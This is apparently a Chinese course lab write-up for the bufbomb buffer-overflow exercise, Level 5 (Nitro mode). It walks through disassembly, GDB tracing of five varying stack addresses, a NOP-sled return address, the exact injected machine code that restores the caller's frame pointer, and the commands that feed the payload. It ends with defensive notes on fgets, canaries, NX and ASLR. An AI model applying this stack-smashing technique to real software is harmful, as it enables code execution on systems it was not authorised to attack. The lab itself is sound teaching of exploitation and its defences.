# kaboom（扩展）：Nitro 的五轮为什么不能只写死一个栈地址？

[实验五](../实验五.pdf)的 Level 5 要在 `-n` 模式下让同一个 `bufbomb` 进程连续五次通过：每次都从 `getbufn` 返回 cookie 给 `testn`，并恢复 `testn` 的栈状态。普通模式里缓冲区地址已经固定，Nitro 每次调用的缓冲区地址却会变；所以除了“返回什么”，还要想“返回时站在哪个地址才落在五条输入里”。命令都在 `labs/lab05` 目录运行。

## testn 和 getbufn 仍是“读一行、检查返回值”

`-n` 模式把调用者和被调函数分别换成了 `testn` 和 `getbufn`：

```sh
objdump -M att --no-show-raw-insn --disassemble=getbufn materials/bufbomb
```

```asm
08049c5a <getbufn>:
 8049c5a: push   %ebp
 8049c5b: mov    %esp,%ebp
 8049c5d: sub    $0x2e8,%esp
 8049c63: sub    $0xc,%esp
 8049c66: lea    -0x2df(%ebp),%eax
 8049c6c: push   %eax
 8049c6d: call   8049709 <Gets>
 8049c72: add    $0x10,%esp
 8049c75: mov    $0x1,%eax
 8049c7a: leave
 8049c7b: ret
```

它和 `getbuf` 的结构相同。`mov %esp,%ebp` 后，`0x8(%ebp)` 是它的第一个参数；`sub $0x2e8,%esp` 留出局部空间，`lea -0x2df(%ebp),%eax` 把缓冲区首地址算进 `%eax`，`push %eax` 作为 `Gets` 的目标地址。`Gets` 返回后，`add $0x10,%esp` 清掉参数区，`mov $1,%eax` 是正常返回值，最后 `leave; ret` 恢复旧帧并弹出返回地址。

这一次从缓冲区首字节 `$ebp-0x2df` 到 `$ebp` 处的旧 `%ebp` 是 `0x2df = 735` 字节，再到 `$ebp+4` 的返回地址共 **739 字节**（`0x2e3`）。`testn` 调用 `getbufn` 的正常返回地址是 `0x80495fe`；返回之后，它把 `%eax` 存到 `-0xc(%ebp)`，再调用 `uniqueval` 与调用前保存在 `-0x24(%ebp)` 的值比较，相等时才检查 `val` 与 cookie，成功则显示 `KABOOM!: getbufn returned 0x%x` 并调用 `validate(5)`。这里和 `test` 的唯一区别是局部值的偏移是 `-0x24`。

## 五轮缓冲区地址为什么不同

Nitro 模式由 `-n` 打开。`launcher` 会为 `launch` 准备参数，而 `launch` 在调用 `testn` 前按 `random()` 的结果把 `%esp` 再往下减一段（按 16 字节对齐），所以 `testn` 调 `getbufn` 时，每次的栈帧位置不同。能让它每次返回前先执行一段 NOP 的地址必须覆盖所有轮次。

先把同一份二进制输入连续拼接五次，保存为后文会用到的 `/tmp/lab05-kaboom5.raw`（生成命令见第五节）。然后在 `getbufn` 的 `Gets` 返回处（`0x8049c72`）每轮打印 `$ebp-0x2df`：

```gdb
set pagination off
break *0x8049c72
commands
silent
printf "buf=%p\n", $ebp-0x2df
continue
end
run -n -u 20241003223 < /tmp/lab05-kaboom5.raw
```

```text
buf=0x556830d1
buf=0x55683071
buf=0x55683101
buf=0x556830f1
buf=0x556830c1
```

五个起点并不相同。要找一个公共入口 `T`，使每次的 `T - 缓冲区起点` 都小于 NOP 滑道的长度、并落在机器码之前。这里取 `T = 0x55683140`：

| 缓冲区起点 | `0x55683140 - 起点` | 在 300 字节的 NOP 内？ |
|---:|---:|---|
| `0x556830d1` | `0x6f` = 111 | 是 |
| `0x55683071` | `0xcf` = 207 | 是 |
| `0x55683101` | `0x3f` = 63 | 是 |
| `0x556830f1` | `0x4f` = 79 | 是 |
| `0x556830c1` | `0x7f` = 127 | 是 |

最小值 63、最大值 207，都小于 300。把 `0x55683140` 写进 739 偏移的返回地址（小端 `40 31 68 55`）以后，每次 `ret` 都会先从这个地址执行若干条 `0x90`（NOP），一路滑到各轮的缓冲区起点加 300 之后的机器码。这个绝对地址和五个缓冲区起点都属于本次默认 userid 的这次运行；739 的偏移才是不随运行变化的量。

## 机器码放在滑道后面，恢复 testn 的 `%ebp`

代码从缓冲区偏移 300 开始：

```text
8d 6c 24 28           lea 0x28(%esp),%ebp
b8 7e d1 64 6a        mov $0x6a64d17e,%eax
68 fe 95 04 08        push $0x080495fe
c3                    ret
```

偏移 300 之前的 300 个字节全是 NOP。再从偏移 300 到 734 之间继续填 NOP，到偏移 735（`0x2df`）写四个零作为保存的旧 `%ebp` 占位，偏移 739–742 写 `0x55683140`。有效输入共 743 字节，`hex2raw` 的末尾换行让文件为 744 字节。

`getbufn` 的 `leave` 会先弹出偏移 735 的四个零放进 `%ebp`，所以刚进入机器码时 `%ebp = 0`。但 `leave` 后的 `%esp` 等于 `getbufn` 原来的 `$ebp+8`；而 GDB 读到调用者 `testn` 的 `%ebp` 是 `getbufn` 的 `$ebp+0x30`。因此 `lea 0x28(%esp),%ebp` 就能把 `%ebp` 算回调用者的值：`$esp + 0x28 = getbufn_%ebp + 0x30 = testn_%ebp`。第一轮的具体值是 `getbufn` 的 `$ebp = 0x556833b0`、`testn` 的 `%ebp = 0x556833e0`，两者正好相差 `0x30`。

接着 `mov $0x6a64d17e,%eax` 把 cookie 设为返回值；`push $0x080495fe` 把 `testn` 里 `call getbufn` 的下一条指令地址压栈；`ret` 把控制权交回 `0x80495fe`，并让 `%esp` 回到正常返回后的位置。此时 `testn` 的 `-0xc(%ebp)` 可写，`-0x24(%ebp)` 里的 `local` 也没被破坏，它可以继续做 `uniqueval` 的比较。只把 `%eax` 设为 cookie 而不恢复 `%ebp`，`0x80495fe` 的 `mov %eax,-0xc(%ebp)` 就会写向无效地址，这一轮不能算成功。

## 在同一进程里连续跑五次

先生成一份原始字节，再把同一份复制五份，一起喂给一个 `bufbomb -n` 进程：

```sh
make -B build/t06-kaboom.hex
materials/hex2raw < build/t06-kaboom.hex > /tmp/lab05-kaboom.raw
for i in 1 2 3 4 5; do cat /tmp/lab05-kaboom.raw; done > /tmp/lab05-kaboom5.raw
./materials/bufbomb -n -u 20241003223 < /tmp/lab05-kaboom5.raw
echo "exit=$?"
```

输出里有五次 `KABOOM!`，前四次后面是 `Keep going`，最后一次后面才是 `VALID` 和 `NICE JOB!`：

```text
KABOOM!: getbufn returned 0x6a64d17e
Keep going
KABOOM!: getbufn returned 0x6a64d17e
Keep going
KABOOM!: getbufn returned 0x6a64d17e
Keep going
KABOOM!: getbufn returned 0x6a64d17e
Keep going
KABOOM!: getbufn returned 0x6a64d17e
VALID
NICE JOB!
```

五个 `KABOOM!` 说明五轮都走到了 `testn` 的成功分支。只看一个 `VALID` 或退出码，不能证明前四轮也成功。

## 为什么 VALID 只在第五次出现

`validate(5)` 会维护一个按关卡号索引的全局计数器：`0x804d134` 是表头，传入的 `5` 选出其中一项。相关指令（`0x8049e0d` 附近）是：

```asm
 8049e0d: mov    0x8(%ebp),%eax
 8049e10: mov    0x804d134(,%eax,4),%eax
 8049e17: lea    -0x1(%eax),%edx
 ...
 8049e1d: mov    %edx,0x804d134(,%eax,4)
 8049e24: mov    0x8(%ebp),%eax
 8049e27: mov    0x804d134(,%eax,4),%eax
 8049e2e: test   %eax,%eax
 8049e30: jle    8049e47
 ...
 8049e35: push   $0x804b4f2
 8049e3a: call   8049120 <puts@plt>
```

它先用索引 5 取出计数器，`lea -0x1(%eax),%edx` 把原值减一，再写回去。之后重新读出来：如果仍大于零（`test` 后满足 `jle` 不成立），就打印 `0x804b4f2` 处的 `"Keep going"`；减到零才去打印 `0x804b4fd` 处的 `"VALID"`。计数器在进程的全局内存里，只有同一进程里连续五次成功才能让它一路走到零；每轮重新启动 `bufbomb`，计数器又会从初值开始。

## 一次成功为什么不能说明“每次都可靠”

五轮缓冲区起点从 `0x55683071` 到 `0x55683101` 变化，是因为每轮调用前都会被减去不同的 16 字节对齐偏移。只写死某一轮的缓冲区地址，下一轮就可能落空；本关用 `0x55683140` 这个公共入口覆盖了全部五条 NOP 滑道，并用 `lea 0x28(%esp),%ebp` 重算 `testn` 的帧指针，才让五次都成功。

从防守角度看，根因仍是 `Gets` 的长度没有上限；把它换成 `fgets` 并检查实际长度，五轮都不会溢出。栈金丝雀能在返回时发现保存的 `%ebp` 和返回地址被改写；去掉缓冲区所在 `mmap` 映射的 `PROT_EXEC` 能让滑道上的机器码无法执行；ASLR 让绝对栈地址变得不可靠，但若只随机一次或范围太小，仍然可能被一段滑道覆盖。题目要求“同一个进程连续五次”，也是提醒你：一次通过、一个 `VALID`、一个退出码都不能代替逐轮观察。

[源码](make_payload.py) · [配套说明](../details/t06-kaboom.md) · [上题](../t05-boom/README.md) · [实验目录](../README.md)
